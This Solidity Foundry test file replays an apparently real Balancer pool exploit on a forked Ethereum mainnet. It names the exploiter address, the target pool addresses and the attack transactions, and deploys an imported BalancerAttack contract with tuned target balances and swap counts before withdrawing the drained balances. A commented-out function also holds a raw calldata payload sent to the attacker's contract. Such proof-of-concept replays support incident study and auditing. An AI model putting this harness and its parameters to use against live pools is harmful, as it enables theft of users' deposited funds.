// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test, console} from "forge-std/Test.sol";
import { BalancerAttack } from "../../src/Balancer/BalancerAttack.sol";

contract BalancerHack is Test {

    address constant EXPLOITER = 0x506D1f9EFe24f0d47853aDca907EB8d89AE03207;
    address constant POOL1 = 0xDACf5Fa19b1f720111609043ac67A9818262850c;
    address constant POOL2 = 0x93d199263632a4EF4Bb438F1feB99e57b4b5f0BD;
    address constant POOL3 = 0x42ED016F826165C2e5976fe5bC3df540C5aD0Af7;
    address constant POOL4 = 0x58AAdFB1Afac0ad7fca1148f3cdE6aEDF5236B6D;

    uint256 targetBlock = 23717396; // For Hack_One - One block before the actual attack
    // uint256 targetBlock = 23717696; // For Hack_Two - One block before the actual attack
    // uint256 targetBlock = 23717705; // For Hack_Three - One block before the actual attack


    address attacker = makeAddr("attacker");

    modifier checkSolvedByPlayer() {
        vm.startPrank(attacker, attacker);
        _;
        vm.stopPrank();
    }

    function setUp() public {
        vm.createSelectFork((vm.envString("MAINNET_FORKING_URL")), targetBlock); // 1 block before attack
    }

    function test_initialState() public view {
        assertEq(block.number, targetBlock, "Incorrect block number");
    }

    // function test_withdrawFunds() public {
    //     vm.startPrank(EXPLOITER);

    //     bytes memory payload = hex'8a4f75d600000000000000000000000000000000000000000000000000000000000000200000000000000000000000000000000000000000000000000000000000000002000000000000000000000000dacf5fa19b1f720111609043ac67a9818262850c00000000000000000000000093d199263632a4ef4bb438f1feb99e57b4b5f0bd';
    //     address balancerAttackAddr = 0x54B53503c0e2173Df29f8da735fBd45Ee8aBa30d;
    //     (bool success, ) = balancerAttackAddr.call(payload);

    // }
    
    //https://etherscan.io/tx/0x6ed07db1a9fe5c0794d44cd36081d6a6df103fab868cdd75d581e3bd23bc9742
    //https://etherscan.io/tx/0xd155207261712c35fa3d472ed1e51bfcd816e616dd4f517fa5959836f5b48569\
    /**
     * @dev Main test/hack function. This replicates the first attack transaction.
     * Also includes the withdrawal of funds in the second transaction. Skipped this for the tests as it's 
     * really not necessary. The asset Deltas are enough to prove the PoC.
     */
    function test_Hack_One() public checkSolvedByPlayer {
        // return;

        address pool1 = 0xDACf5Fa19b1f720111609043ac67A9818262850c;
        // TargetBalances and numSwaps are calculated off-chain and passed in the constructor
        uint256 targetBalance1 = 67000;
        uint256 numSwaps1 = 30;

        uint256 targetBalance2 = 1e11;
        uint256 numSwaps2 = 25;

        /**
         * @dev looking at the various transactions, I'm fairly sure the constructor is hardcoded for two pools and their respective 
         * targetBalances and numSwaps as shown. Not a dynamic array or anything.
         */        
        BalancerAttack balancerAttack = new BalancerAttack(POOL1, targetBalance1, numSwaps1, POOL2, targetBalance2, numSwaps2);

        vm.roll(block.number + 1);

        address[] memory pools = new address[](2);
        pools[0] = POOL1;
        pools[1] = POOL2;

        balancerAttack.withdrawBalances(pools);
    }

    //https://etherscan.io/tx/0x6256d6e9e6effe2692ba97f7f5047c0e3f6d8cc6407e84b80cf9e7c89636c422
    ///@dev This is just another run/test using another pool. This pool had 4 total tokens, rather than 3 like the other two pools used in the other tests.
    function test_Hack_Two() public checkSolvedByPlayer {
        return; // comment out when you want to run this test

        // TargetBalances and numSwaps are calculated off-chain and passed in the constructor
        uint256 targetBalance1 = 50000000000;
        uint256 numSwaps1 = 30;

        address emptyPool = address(0);
        uint256 targetBalance2 = 0;
        uint256 numSwaps2 = 0;

            
        BalancerAttack balancerAttack = new BalancerAttack(POOL3, targetBalance1, numSwaps1, emptyPool, targetBalance2, numSwaps2);
        
    }

    //https://etherscan.io/tx/0x2a0ead4ee9b17a1afa5bfe3dc152833a957f2d25dd9b4b86d68f2c87bdacf69c
    ///@dev This is just another run/test
    function test_Hack_Three() public checkSolvedByPlayer {
        return; // comment out when you want to run this test

        // TargetBalances and numSwaps are calculated off-chain and passed in the constructor
        uint256 targetBalance1 = 1000000000;
        uint256 numSwaps1 = 20;

        address emptyPool = address(0);
        uint256 targetBalance2 = 0;
        uint256 numSwaps2 = 0;

            
        BalancerAttack balancerAttack = new BalancerAttack(POOL4, targetBalance1, numSwaps1, emptyPool, targetBalance2, numSwaps2);
        
    }
}
